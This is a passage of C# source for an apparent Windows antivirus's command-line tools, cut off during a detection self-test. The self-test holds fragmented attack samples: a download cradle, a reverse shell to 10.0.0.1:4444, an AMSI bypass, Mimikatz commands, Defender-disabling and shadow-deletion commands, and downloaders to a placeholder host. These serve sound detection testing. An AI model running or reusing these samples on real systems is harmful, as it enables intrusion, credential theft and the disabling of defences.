using System.Diagnostics;
using System.IO.Compression;
using System.Runtime.InteropServices;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Rules;
using Rempart.Core.Engine.Yara;
using Rempart.Core.Models;
using Rempart.Core.Services;
using Rempart.Core.Util;

namespace Rempart.Service.Cli;

/// <summary>
/// Outils en ligne de commande :
///   Rempart.Service.exe --scan &lt;fichier|dossier&gt;   analyse sans service
///   Rempart.Service.exe --selftest                  vérifie le moteur sur des échantillons inoffensifs générés en mémoire
/// </summary>
public static class CliTools
{
    /// <summary>Dossier de signatures supplémentaire passé par --sigdir (prioritaire).</summary>
    public static string? ExtraSignatureDirectory { get; set; }

    /// <summary>--no-yara : analyse sans les règles YARA (mesures de performance comparatives).</summary>
    public static bool DisableYara { get; set; }

    /// <summary>--limit N : n'analyse que les N premiers fichiers (mesures rapides).</summary>
    public static int FileLimit { get; set; }

    /// <summary>--sensitivity standard|high|maximum : seuils utilisés par --scan.</summary>
    public static Sensitivity Sensitivity { get; set; } = Sensitivity.Standard;

    private static List<string> SignatureDirectories()
    {
        var dirs = new List<string>();
        if (!string.IsNullOrEmpty(ExtraSignatureDirectory))
        {
            dirs.Add(Path.GetFullPath(ExtraSignatureDirectory));
        }

        dirs.AddRange(RempartPaths.SignatureDirectories(includeUserCache: true));
        return dirs.Distinct(StringComparer.OrdinalIgnoreCase).ToList();
    }

    private static ScanEngine CreateEngine(bool quiet = false)
    {
        var exclusions = new ExclusionManager(storePath: null);
        var signatures = new SignatureDatabase();
        var dirs = SignatureDirectories();
        foreach (string dir in dirs)
        {
            signatures.LoadDirectory(dir);
        }

        var rules = RuleEngine.LoadDefault(RempartPaths.Rules);
        var engine = new ScanEngine(signatures, rules, new TrustVerifier(), exclusions);
        var sw = Stopwatch.StartNew();
        engine.Yara = DisableYara ? YaraEngine.Empty : YaraEngine.LoadFromDirectories(dirs);
        if (!quiet && engine.Yara.RuleCount > 0)
        {
            Console.WriteLine($"(moteur YARA : {engine.Yara.RuleCount} règles chargées en {sw.Elapsed.TotalSeconds:F1} s)");
        }

        return engine;
    }

    public static int CommandAudit() => ToolTests.CommandAudit(CreateEngine(quiet: true));

    /// <summary>
    /// Outil de développement : juge des lignes de commande lues dans un fichier (une par ligne :
    /// « étiquette TAB programme TAB parent TAB commande »), comme le ferait le blocage au lancement.
    /// </summary>
    public static int JudgeCommands(string file)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine(quiet: true);
        var options = new ScanOptions();
        foreach (string line in File.ReadLines(file))
        {
            const char Tab = (char)9;
            var parts = line.Split(Tab, 4);
            if (parts.Length < 4)
            {
                continue;
            }

            var a = CommandLineAnalyzer.Analyze(engine.Rules, parts[1], parts[3], parts[2].Length > 0 ? parts[2] : null);
            string level = a.Score >= options.MaliciousThreshold ? "BLOQUE" : a.Score >= options.SuspiciousThreshold ? "PAUSE" : a.Score > 0 ? "VU" : "RIEN";
            string shown = parts[3].Length > 150 ? parts[3][..150] + "…" : parts[3];
            Console.WriteLine(string.Join(Tab, parts[0], level, a.Score, Path.GetFileName(parts[1]), shown));
            foreach (var f in a.Findings)
            {
                Console.WriteLine($"{Tab}{Tab}· {f.RuleId} {f.Score} {f.Description}");
            }

            // Programme absent de ce PC (charge d'un test) : le bouclier Processus le trouverait non signé, hors des dossiers
            // d'installation, donc « inconnu, surveillé » — ou déguisé s'il porte le nom d'un outil Sysinternals.
            string img = parts[1];
            if (!File.Exists(img) && img.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) &&
                ScanEngine.GetLocationTrust(img) == ScanEngine.LocationTrust.None)
            {
                bool fake = ToolAbuse.IsSysinternalsName(img);
                Console.WriteLine(string.Join(Tab, parts[0], fake ? "PAUSE" : "VU", fake ? 60 : 5, "FICHIER",
                    fake ? "outil Microsoft déguisé (non signé)" : "programme inconnu non signé (surveillé)"));
            }

            // Bloc de script PowerShell écrit dans la commande (« & {…} », « -Command … ») : PowerShell le soumet à AMSI,
            // que le bouclier Scripts analyse comme un script en mémoire.
            if (InlinePowerShell(parts[1], parts[3]) is { } script)
            {
                var r = engine.ScanBuffer(Encoding.Unicode.GetBytes(script), "memoire.ps1", options, executed: true);
                string amsiLevel = r.Score >= options.MaliciousThreshold ? "BLOQUE" : r.Score >= options.SuspiciousThreshold ? "PAUSE" : r.Score > 0 ? "VU" : "RIEN";
                Console.WriteLine(string.Join(Tab, parts[0], amsiLevel, r.Score, "AMSI", script.Length > 150 ? script[..150] + "…" : script));
                foreach (var f in r.Findings)
                {
                    Console.WriteLine($"{Tab}{Tab}· {f.RuleId} {f.Score} {f.Description}");
                }
            }
        }

        return 0;
    }

    private static string? InlinePowerShell(string image, string command) =>
        Path.GetFileName(image).ToLowerInvariant() is "powershell.exe" or "pwsh.exe" ? CommandLineAnalyzer.InlineScript(command) : null;

    public static int SentinelBench(SentinelMode mode, int seconds, string? folder, bool ignoreLoad) =>
        SentinelTools.Bench(CreateEngine(), mode, seconds, folder, ignoreLoad);

    // ------------------------------------------------------------------ Signatures

    public static int UpdateSignatures(string? outDir, string? abuseChKey)
    {
        Console.OutputEncoding = Encoding.UTF8;
        string target = outDir is not null
            ? Path.GetFullPath(outDir)
            : RempartPaths.IsElevated() ? RempartPaths.Signatures : RempartPaths.UserSignatureCache;
        Console.WriteLine($"Mise à jour des signatures dans {target}");
        Console.WriteLine("(simples téléchargements de listes publiques : aucune donnée de ce PC n'est envoyée)");
        Console.WriteLine();
        var result = SignatureUpdater.UpdateAsync(target, abuseChKey, m => Console.WriteLine("  " + m), CancellationToken.None)
            .GetAwaiter().GetResult();
        Console.WriteLine();
        Console.WriteLine(result.ToString());
        return result.YaraRules > 0 || result.IpAddresses > 0 ? 0 : 1;
    }

    /// <summary>
    /// Juge toutes les inscriptions de démarrage actuelles comme si elles venaient d'apparaître : vérifie que le bouclier
    /// « Démarrage automatique » ne prendrait pas les logiciels installés pour des menaces (faux positifs).
    /// </summary>
    public static int PersistenceAudit()
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine(quiet: true);
        var options = new ScanOptions { UseCache = false };
        var entries = Rempart.Service.Shields.PersistenceShield.CurrentEntries()
            .Where(c => !(c.Kind == Rempart.Service.Shields.PersistenceKind.SensitiveValue && string.IsNullOrEmpty(c.NewData)))
            .ToList();
        Console.WriteLine($"{entries.Count} inscription(s) de démarrage automatique sur ce PC :");
        Console.WriteLine();
        int suspicious = 0, malicious = 0;
        foreach (var change in entries.OrderBy(c => c.Label))
        {
            var v = Rempart.Service.Shields.PersistenceAnalyzer.Evaluate(change, engine, options);
            string level = v.Score >= options.MaliciousThreshold ? "MALVEILLANT" : v.Score >= options.SuspiciousThreshold ? "SUSPECT" : "ok";
            if (level == "SUSPECT")
            {
                suspicious++;
            }
            else if (level == "MALVEILLANT")
            {
                malicious++;
            }

            Console.ForegroundColor = level switch { "MALVEILLANT" => ConsoleColor.Red, "SUSPECT" => ConsoleColor.Yellow, _ => ConsoleColor.Green };
            Console.Write($"[{level,-11}] {v.Score,3}  ");
            Console.ResetColor();
            string data = change.NewData ?? "";
            Console.WriteLine($"{change.Label} — {(change.Name.Length == 0 ? "(par défaut)" : change.Name)} = {(data.Length > 110 ? data[..110] + "…" : data)}");
            if (level != "ok")
            {
                Console.WriteLine($"                   {v.Reason}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"Bilan : {entries.Count - suspicious - malicious} ordinaire(s), {suspicious} suspecte(s), {malicious} malveillante(s).");
        return malicious > 0 ? 1 : 0;
    }

    /// <summary>
    /// Audit « Discernement » : ce que le moteur de jugement penserait des programmes NON approuvés qui tournent en ce
    /// moment (threads démarrés hors de tout fichier, code en mémoire sans fichier). Sert à vérifier l'absence de faux
    /// positifs sur un vrai PC avant de livrer.
    /// </summary>
    public static int BehaviorAudit()
    {
        Console.OutputEncoding = Encoding.UTF8;
        var trust = new TrustVerifier();
        var options = new ScanOptions();
        int self = Environment.ProcessId, trusted = 0, unreadable = 0, watched = 0, pause = 0, stop = 0;
        Console.WriteLine("Programmes non approuvés en cours d'exécution (les programmes signés par un éditeur reconnu ne sont jamais jugés) :");
        Console.WriteLine();
        foreach (var p in Native.ProcessNative.Snapshot().OrderBy(p => p.ExeName, StringComparer.OrdinalIgnoreCase))
        {
            if (p.Pid <= 4 || p.Pid == self)
            {
                continue;
            }

            string? image = Native.ProcessNative.GetImagePath(p.Pid);
            if (image is null || image.Length < 3 || image[1] != ':')
            {
                unreadable++;
                continue;
            }

            bool abusable = Core.ProcessTracker.IsAbusable(image);
            var level = trust.Verify(image).Level;
            if ((!abusable && (level is TrustLevel.Microsoft or TrustLevel.Signed || Behavior.BehaviorJudge.IsStoreApp(image))) ||
                image.StartsWith(@"C:\Program Files\Rempart\", StringComparison.OrdinalIgnoreCase))
            {
                trusted++;
                continue;
            }

            watched++;
            var (factor, traits) = Behavior.BehaviorJudge.AssessReputation(image, level, abusable);
            var weights = new List<int>();
            var notes = new List<string>();
            var threads = Native.MemoryInspector.ThreadStarts(p.Pid);
            int hiddenThreads = threads.Count(t => Native.MemoryInspector.InspectAddress(p.Pid, t.Start).OutsideAnyFile);
            if (hiddenThreads > 0)
            {
                weights.Add(70);
                notes.Add($"{hiddenThreads} thread(s) démarré(s) hors de tout fichier");
            }

            if (!abusable)
            {
                var report = Native.MemoryInspector.Scan(p.Pid);
                if (report is null)
                {
                    notes.Add("mémoire illisible (droits)");
                }
                else if (report.HasJitRuntime)
                {
                    notes.Add("moteur à compilation à la volée : mémoire de code ignorée");
                }
                else
                {
                    if (report.CodeOutsideFiles.Count > 0)
                    {
                        weights.Add(report.HasWritableCodeOutsideFiles ? 35 : 20);
                        notes.Add($"{report.CodeOutsideFiles.Count} zone(s) de code sans fichier ({report.CodeOutsideFilesBytes / 1024} Ko" +
                                  $"{(report.HasWritableCodeOutsideFiles ? ", modifiables" : "")})");
                    }

                    var rwx = report.WritableModuleCode.Where(m => !string.Equals(m.Module, report.MainModule, StringComparison.OrdinalIgnoreCase))
                        .Select(m => m.Module).Distinct(StringComparer.OrdinalIgnoreCase).ToList();
                    if (rwx.Count > 0)
                    {
                        weights.Add(20);
                        notes.Add($"bibliothèque à code modifiable : {string.Join(", ", rwx.Take(3))}");
                    }
                }
            }

            int score = Behavior.BehaviorJudge.Combine(weights, factor);
            string verdict = score >= options.MaliciousThreshold ? "ARRÊT" : score >= options.SuspiciousThreshold ? "PAUSE" : "ok";
            if (verdict == "ARRÊT")
            {
                stop++;
            }
            else if (verdict == "PAUSE")
            {
                pause++;
            }

            Console.ForegroundColor = verdict switch { "ARRÊT" => ConsoleColor.Red, "PAUSE" => ConsoleColor.Yellow, _ => ConsoleColor.Green };
            Console.Write($"[{verdict,-5}] {score,3}  ");
            Console.ResetColor();
            Console.WriteLine($"{p.ExeName} (PID {p.Pid}) - {string.Join(", ", traits)}");
            Console.WriteLine($"                {image}");
            if (notes.Count > 0)
            {
                Console.WriteLine($"                {string.Join(" ; ", notes)}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"Bilan : {trusted} programme(s) approuvé(s) non jugé(s), {unreadable} illisible(s) (droits), {watched} surveillé(s) : " +
                          $"{watched - pause - stop} ordinaire(s), {pause} mis en pause, {stop} arrêté(s).");
        Console.WriteLine("Note : l'audit voit l'état actuel ; en temps réel, Rempart voit aussi les actions (threads créés dans d'autres programmes…).");
        return stop > 0 ? 1 : 0;
    }

    /// <summary>
    /// Contrôle anti-faux positifs des signatures de charges d'attaque : elles ne doivent correspondre à AUCUN programme
    /// légitime (toutes les DLL et EXE de System32 et Program Files sont passés au crible).
    /// </summary>
    public static int MemorySignatureCheck()
    {
        Console.OutputEncoding = Encoding.UTF8;
        int files = 0, hits = 0;
        var roots = new[] { Environment.SystemDirectory, Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles) };
        foreach (string root in roots)
        {
            IEnumerable<string> candidates;
            try
            {
                candidates = Directory.EnumerateFiles(root, "*.*", new EnumerationOptions { RecurseSubdirectories = true, IgnoreInaccessible = true })
                    .Where(f => f.EndsWith(".dll", StringComparison.OrdinalIgnoreCase) || f.EndsWith(".exe", StringComparison.OrdinalIgnoreCase));
            }
            catch
            {
                continue;
            }

            foreach (string file in candidates)
            {
                byte[] data;
                try
                {
                    if (new FileInfo(file).Length > 40 * 1024 * 1024)
                    {
                        continue;
                    }

                    data = File.ReadAllBytes(file);
                }
                catch
                {
                    continue;
                }

                files++;
                if (Behavior.ShellcodeSignatures.Find(data) is { } name)
                {
                    hits++;
                    Console.WriteLine($"  CORRESPONDANCE : {file} -> {name}");
                }
            }
        }

        Console.WriteLine($"{files} programmes et bibliothèques légitimes analysés : {hits} correspondance(s).");
        return hits > 0 ? 1 : 0;
    }

    [DllImport("kernel32.dll")]
    private static extern uint GetCurrentThreadId();

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool VirtualFree(IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

    public static int YaraStats(string? profileFile)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var dirs = SignatureDirectories();
        var sw = Stopwatch.StartNew();
        var yara = YaraEngine.LoadFromDirectories(dirs, m => Console.WriteLine(m));
        if (profileFile is not null)
        {
            byte[] data = File.ReadAllBytes(profileFile);
            if (data.Length > 16 * 1024 * 1024)
            {
                Array.Resize(ref data, 16 * 1024 * 1024);
            }

            var t = Stopwatch.StartNew();
            var findings = yara.Scan(data, data.Length, data.Length, null, FileKind.PE);
            Console.WriteLine($"Analyse YARA de {Path.GetFileName(profileFile)} ({data.Length / 1048576.0:F1} Mo) : {t.ElapsedMilliseconds} ms, {findings.Count} règle(s)");
            t.Restart();
            var profile = yara.ProfileAtoms(data);
            Console.WriteLine($"Passage seul de l'automate : {t.ElapsedMilliseconds} ms");
            foreach (var (rule, id, atom, hits) in profile)
            {
                Console.WriteLine($"   {hits,9} × {atom,-26} {rule} {id}");
            }

            return 0;
        }
        Console.WriteLine($"Dossiers : {string.Join(" ; ", dirs.Where(Directory.Exists))}");
        Console.WriteLine($"Chargement : {sw.Elapsed.TotalSeconds:F2} s — mémoire gérée : {GC.GetTotalMemory(true) / 1048576.0:F0} Mo");
        Console.WriteLine($"Règles actives : {yara.RuleCount} · ignorées : {yara.SkippedCount}");
        foreach (var (reason, count) in yara.SkipReasons.OrderByDescending(p => p.Value).Take(15))
        {
            Console.WriteLine($"   {count,6} × {reason}");
        }

        foreach (var group in yara.Rules.Where(r => !r.IsPrivate).GroupBy(r => r.Category).OrderByDescending(g => g.Count()))
        {
            Console.WriteLine($"   {group.Key,-12} {group.Count(),6} règles (score moyen {group.Average(r => r.Score):F0})");
        }

        return 0;
    }

    public static int Scan(string target, bool allFiles)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine();
        var (maliciousThreshold, suspiciousThreshold) = new AppSettings { Sensitivity = Sensitivity }.Thresholds;
        var options = new ScanOptions { UseCache = false, MaliciousThreshold = maliciousThreshold, SuspiciousThreshold = suspiciousThreshold };
        var files = new List<string>();
        if (File.Exists(target))
        {
            files.Add(Path.GetFullPath(target));
        }
        else if (Directory.Exists(target))
        {
            // Comme l'analyse complète : seuls les types à risque, sauf avec --all.
            files.AddRange(Directory.EnumerateFiles(target, "*", new EnumerationOptions { RecurseSubdirectories = true, IgnoreInaccessible = true })
                .Where(f => allFiles || FileTypeDetector.IsInteresting(f)));
        }
        else
        {
            Console.Error.WriteLine($"Introuvable : {target}");
            return 2;
        }

        if (FileLimit > 0 && files.Count > FileLimit)
        {
            files = files.Take(FileLimit).ToList();
        }

        var sw = Stopwatch.StartNew();
        int threats = 0;
        long bytes = 0;
        var slowest = new List<(double Ms, long Size, string Path)>();
        var yaraHits = new Dictionary<string, (int Count, string Example)>(StringComparer.Ordinal);
        foreach (string file in files)
        {
            var one = Stopwatch.StartNew();
            var r = engine.ScanFile(file, options);
            double ms = one.Elapsed.TotalMilliseconds;
            long size = r.Size;
            bytes += size;
            slowest.Add((ms, size, file));
            foreach (var f in r.Findings.Where(f => f.RuleId.StartsWith("YARA.", StringComparison.Ordinal)))
            {
                yaraHits[f.RuleId] = yaraHits.TryGetValue(f.RuleId, out var h) ? (h.Count + 1, h.Example) : (1, file);
            }
            if (files.Count == 1 || r.IsThreat || r.Error is not null)
            {
                Print(r);
            }

            if (r.IsThreat)
            {
                threats++;
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{files.Count} fichier(s) analysé(s) en {sw.Elapsed.TotalSeconds:F1} s ({bytes / 1048576.0:F0} Mo, " +
                          $"{bytes / 1048576.0 / Math.Max(0.001, sw.Elapsed.TotalSeconds):F1} Mo/s) — {threats} menace(s) / élément(s) suspect(s).");
        if (files.Count > 1)
        {
            Console.WriteLine("Fichiers les plus longs à analyser :");
            foreach (var (ms, size, path) in slowest.OrderByDescending(s => s.Ms).Take(12))
            {
                Console.WriteLine($"   {ms,8:F0} ms  {size / 1048576.0,7:F1} Mo  {path}");
            }
        }

        if (yaraHits.Count > 0)
        {
            Console.WriteLine("Règles YARA déclenchées (y compris sur des fichiers finalement sains) :");
            foreach (var (rule, (count, example)) in yaraHits.OrderByDescending(p => p.Value.Count))
            {
                Console.WriteLine($"   {count,5} × {rule}   ex. {example}");
            }
        }
        return threats > 0 ? 1 : 0;
    }

    private static void Print(ScanResult r)
    {
        var color = r.Verdict switch
        {
            Verdict.Malicious => ConsoleColor.Red,
            Verdict.Suspicious => ConsoleColor.Yellow,
            _ => ConsoleColor.Green
        };
        Console.ForegroundColor = color;
        Console.Write($"[{r.Verdict,-10}] ");
        Console.ResetColor();
        Console.WriteLine($"{r.DisplayPath}");
        Console.WriteLine($"             score {r.Score}/100 · type {r.Kind} · confiance {r.Trust}{(r.Signer is null ? "" : $" ({r.Signer})")} · {r.DurationMs:F0} ms");
        if (r.ThreatName is not null)
        {
            Console.WriteLine($"             menace : {r.ThreatName}");
        }

        if (r.Error is not null)
        {
            Console.WriteLine($"             erreur : {r.Error}");
        }

        if (r.SkipReason is not null)
        {
            Console.WriteLine($"             ignoré : {r.SkipReason}");
        }

        foreach (var f in r.Findings)
        {
            Console.WriteLine($"               · {f}");
        }
    }

    // ------------------------------------------------------------------ Auto-test

    /// <summary>Assemble une chaîne à l'exécution (évite que nos binaires contiennent des motifs sensibles contigus).</summary>
    private static string S(params string[] parts) => string.Concat(parts);

    public static int SelfTest()
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine();
        var options = new ScanOptions { UseCache = false };
        int failures = 0;

        void Check(string name, Verdict actual, int score, Func<Verdict, bool> expectation, string expected)
        {
            bool ok = expectation(actual);
            if (!ok)
            {
                failures++;
            }

            Console.ForegroundColor = ok ? ConsoleColor.Green : ConsoleColor.Red;
            Console.Write(ok ? "  RÉUSSI " : "  ÉCHEC  ");
            Console.ResetColor();
            Console.WriteLine($"{name,-58} → {actual} ({score}/100), attendu : {expected}");
        }

        void Buffer(string name, string content, string virtualName, Func<Verdict, bool> expectation, string expected)
        {
            var r = engine.ScanBuffer(Encoding.UTF8.GetBytes(content), virtualName, options);
            Check(name, r.Verdict, r.Score, expectation, expected);
            if (!expectation(r.Verdict))
            {
                foreach (var f in r.Findings)
                {
                    Console.WriteLine($"             · {f}");
                }
            }
        }

        void Command(string name, string image, string cmd, string? parent, Func<Verdict, bool> expectation, string expected)
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, cmd, parent);
            var v = a.Score >= options.MaliciousThreshold ? Verdict.Malicious : a.Score >= options.SuspiciousThreshold ? Verdict.Suspicious : Verdict.Clean;
            Check(name, v, a.Score, expectation, expected);
        }

        static bool Malicious(Verdict v) => v == Verdict.Malicious;
        static bool AtLeastSuspicious(Verdict v) => v != Verdict.Clean;
        static bool Clean(Verdict v) => v == Verdict.Clean;

        Console.WriteLine($"Rempart — auto-test du moteur ({engine.Rules.Rules.Count} règles, {engine.Signatures.Count} signature(s) d'empreintes)");
        Console.WriteLine();

        string testFile = string.Join("-", "REMPART", "ANTIVIRUS", "TEST", "FILE", "7F3A9C");
        Buffer("Fichier de test Rempart", testFile, "test.txt", Malicious, "Malicious");

        string eicar = S(@"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*");
        Buffer("Fichier de test EICAR (68 octets)", eicar, "eicar.com", Malicious, "Malicious");

        Buffer("Script PowerShell ordinaire", "Get-ChildItem C:\\Temp | Where-Object Length -gt 1MB | Sort-Object Name\n", "clean.ps1", Clean, "Clean");
        Buffer("Fichier texte ordinaire", "Liste de courses : pain, lait, oeufs, pommes.\n", "notes.txt", Clean, "Clean");

        string cradle = S("IE", "X (New-Object Net.Web", "Client).Download", "String('http://exemple.invalid/a.ps1')");
        Buffer("Téléchargement + exécution en mémoire (PowerShell)", cradle, "dl.ps1", AtLeastSuspicious, "Suspicious ou Malicious");

        string revshell = S("$c = New-Object System.Net.Sockets.TCP", "Client('10.0.0.1',4444);$s = $c.Get", "Stream();",
            "[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){$d = (New-Object Text.ASCIIEncoding).GetString($b,0,$i);",
            "$o = (ie", "x $d 2>&1 | Out-String );}");
        Buffer("Shell inversé PowerShell", revshell, "rs.ps1", Malicious, "Malicious");

        string amsi = S("[Ref].Assembly.GetType('System.Management.Automation.Amsi", "Utils').GetField('amsi", "Init", "Failed','NonPublic,Static').SetValue($null,$true)");
        Buffer("Contournement AMSI", amsi, "bypass.ps1", Malicious, "Malicious");

        string mimi = S("privilege", "::debug\nseku", "rlsa::logon", "passwords\nexit");
        Buffer("Commandes Mimikatz", mimi, "m.ps1", Malicious, "Malicious");
        Buffer("Fichier de test EICAR enregistré en .txt", eicar, "eicar.txt", Malicious, "Malicious");
        // Un rapport ou un journal qui CITE une attaque n'est pas une attaque (journal de Rempart, notes, rapport d'incident).
        string report = "Rapport du test T1053.005 - commande observée : cmd /c powershell -Command I" +
            S("EX([System.Text.Encoding]::ASCII.GetString([System.Convert]::From", "Base64String((Get-ItemProperty HKCU:\\SOFTWARE\\X).test)))\n") +
            mimi + "\n" + amsi + "\n";
        Buffer("Rapport texte citant des commandes d'attaque (.txt)", report, "RAPPORT.txt", Clean, "Clean (faux positif corrigé)");
        Buffer("Journal de Rempart citant des commandes d'attaque (.jsonl)", "{\"title\":\"Bloqué\",\"detail\":\"" + report.Replace("\\", "\\\\").Replace("\"", "'").Replace("\n", " ") + "\"}\n",
            "activity-20261201.jsonl", Clean, "Clean (faux positif corrigé)");
        // …mais le même texte EN COURS D'EXÉCUTION est un script, quel que soit le nom de son fichier.
        {
            var executed = engine.ScanBuffer(Encoding.UTF8.GetBytes(mimi), "memoire.txt", options, executed: true);
            Check("Texte .txt EXÉCUTÉ (contenu transmis par AMSI)", executed.Verdict, executed.Score, Malicious, "Malicious");
            string scriptName = Rempart.Service.Shields.ScriptShield.VirtualName("VBScript", @"C:\Users\Bob\notes.txt");
            Truth("Script VBScript lancé depuis un fichier .txt", scriptName.EndsWith(".vbs", StringComparison.Ordinal), "traité comme un script");
        }

        // Le module Defender de Microsoft (chargé par Get-MpComputerStatus) contient les NOMS des réglages, sans les désactiver.
        string defenderModule = S("[bool]\n${Disable", "RealtimeMonitoring},\nif ($PSBoundParameters.ContainsKey('Disable", "RealtimeMonitoring')) { }\n");
        Buffer("Code du module Defender de Microsoft (noms des réglages)", defenderModule, "ConfigDefender.psm1", Clean, "Clean (faux positif corrigé)");
        Buffer("Désactivation de Defender (Set-MpPreference)", S("Set-MpPref", "erence -Disable", "RealtimeMonitoring $true\n"), "off.ps1", Malicious, "Malicious");
        Buffer("Désactivation de Defender (paramètres groupés)", S("$p = @{ Disable", "RealtimeMonitoring = $true }\n"), "splat.ps1", Malicious, "Malicious");
        Buffer("Désactivation de Defender (registre, sans -Name)", S("Set-ItemProperty 'HKLM:\\X' 'Disable", "AntiSpyware' 1\n"), "reg.ps1", Malicious, "Malicious");
        Buffer("Désactivation de Defender (registre)", S("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v Disable", "AntiSpyware /t REG_DWORD /d 1 /f\n"),
            "off.bat", Malicious, "Malicious");

        string shellcode = S("$k = Add-Type -MemberDefinition '[Dll", "Import(\"kernel32.dll\")] public static extern IntPtr Virtual", "Alloc(IntPtr a, uint b, uint c, uint d);",
            "[DllImport(\"kernel32.dll\")] public static extern IntPtr Create", "Thread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);' -Name W -PassThru");
        Buffer("Exécuteur de shellcode PowerShell", shellcode, "sc.ps1", Malicious, "Malicious");

        string vbs = S("Set o = CreateObject(\"MSXML2.XML", "HTTP\")\no.Open \"GET\", \"http://exemple.invalid/p.exe\", False\no.Send\nSet s = CreateObject(\"ADODB.Str", "eam\")\n",
            "s.SaveToFile \"p.exe\"\nCreateObject(\"WScript.Sh", "ell\").Run \"p.exe\"");
        Buffer("Téléchargeur VBScript", vbs, "dl.vbs", AtLeastSuspicious, "Suspicious ou Malicious");

        // Faux positif corrigé : un éditeur de code (VS Code, Cursor…) cite des commandes PowerShell dans son JavaScript.
        // (Reproduit ce que contiennent réellement ces fichiers : instructions d'installation « irm … | iex », cmdlets Web.)
        string editorBundle = S("const shell = require('child_process');\nconst hints = { windows: 'ir", "m https://exemple.invalid/install.ps1 | i",
            "ex', fetch: 'Invoke-Web", "Request -Uri $url -OutFile $dest' };\n",
            "class Store { getNumber(e,t){ return parseInt(this.get(e),10); } getObject(e,t){ return JSON.parse(this.get(e)); } }\n",
            "function install(){ return shell.spawn('powershell', ['-NoProfile', '-Command', hints.windows]); }\nmodule.exports = { install, Store };\n");
        Buffer("Commande PowerShell citée dans du JavaScript (VS Code)", editorBundle, "workbench.desktop.main.js", Clean, "Clean (faux positif corrigé)");

        string jsDropper = S("var sh = new Active", "XObject(\"WScript.Sh", "ell\");\nsh.Run(\"powershell -c i",
            "ex ((New-Object Net.Web", "Client).Download", "String('http://exemple.invalid/a.ps1'))\", 0);");
        Buffer("Dropper JScript lançant PowerShell", jsDropper, "facture.js", AtLeastSuspicious, "Suspicious ou Malicious");

        // Archive ZIP en mémoire contenant le fichier de test
        using (var ms = new MemoryStream())
        {
            using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
            {
                var entry = zip.CreateEntry("dossier/facture.js");
                using var w = new StreamWriter(entry.Open());
                w.Write(testFile);
            }

            var r = engine.ScanBuffer(ms.ToArray(), "archive.zip", options);
            Check("Menace cachée dans une archive ZIP", r.Verdict, r.Score, Malicious, "Malicious");
        }

        var doubleExt = engine.ScanBuffer(new byte[] { (byte)'M', (byte)'Z', 0, 0, 0, 0 }, "facture.pdf.exe", options);
        Check("Double extension trompeuse (facture.pdf.exe)", doubleExt.Verdict, doubleExt.Score, AtLeastSuspicious, "Suspicious ou Malicious");

        var lnkHeader = new byte[76];
        new byte[] { 0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0 }.CopyTo(lnkHeader, 0);
        var recent = engine.ScanBuffer(lnkHeader, @"C:\Users\Bob\AppData\Roaming\Microsoft\Windows\Recent\photos-vacances.zip.lnk", options);
        Check("Raccourci Windows « Récents » (photos.zip.lnk)", recent.Verdict, recent.Score, Clean, "Clean (faux positif corrigé)");

        bool storeRecognized = ScanEngine.GetLocationTrust(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles),
            @"WindowsApps\Editeur.App_1.0_x64__abc\app\lecteur.exe")) == ScanEngine.LocationTrust.StorePackage;
        Check("Emplacement « Application du Store » reconnu", storeRecognized ? Verdict.Clean : Verdict.Suspicious, 0, Clean,
            "Clean (jamais d'heuristique ni de quarantaine)");

        Console.WriteLine();
        string encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes(cradle));
        Command("PowerShell caché + commande encodée", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            $"powershell.exe -nop -w hidden -enc {encoded}", @"C:\Windows\explorer.exe", Malicious, "Malicious");
        Command("Suppression des clichés instantanés", @"C:\Windows\System32\vssadmin.exe", S("vssadmin.exe delete ", "shadows /all /quiet"),
            @"C:\Users\Public\x.exe", Malicious, "Malicious");
        Command("Word qui lance PowerShell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -c whoami",
            @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", AtLeastSuspicious, "Suspicious ou Malicious");
        Command("Faux svchost.exe dans Temp", @"C:\Users\Bob\AppData\Local\Temp\svchost.exe", "svchost.exe -k netsvcs", null, Malicious, "Malicious");
        Command("certutil détourné pour télécharger", @"C:\Windows\System32\certutil.exe",
            S("certutil.exe -url", "cache -split -f http://exemple.invalid/a.exe a.exe"), @"C:\Windows\System32\cmd.exe", AtLeastSuspicious, "Suspicious ou Malicious");
        Command("Lancement ordinaire du Bloc-notes", @"C:\Windows\System32\notepad.exe", "notepad.exe C:\\Users\\Bob\\notes.txt",
            @"C:\Windows\explorer.exe", Clean, "Clean");

        // Accès à la mémoire de LSASS (bouclier Anti-espion) : preuve exigée avant tout arrêt.
        Console.WriteLine();
        void Lsass(string name, string image, string cmd, TrustLevel trust, uint access, Func<Verdict, bool> expectation, string expected)
        {
            var (score, _) = Rempart.Service.Shields.SpywareShield.ClassifyLsassAccess(image, cmd, trust, access);
            var v = score >= options.MaliciousThreshold ? Verdict.Malicious : score >= options.SuspiciousThreshold ? Verdict.Suspicious : Verdict.Clean;
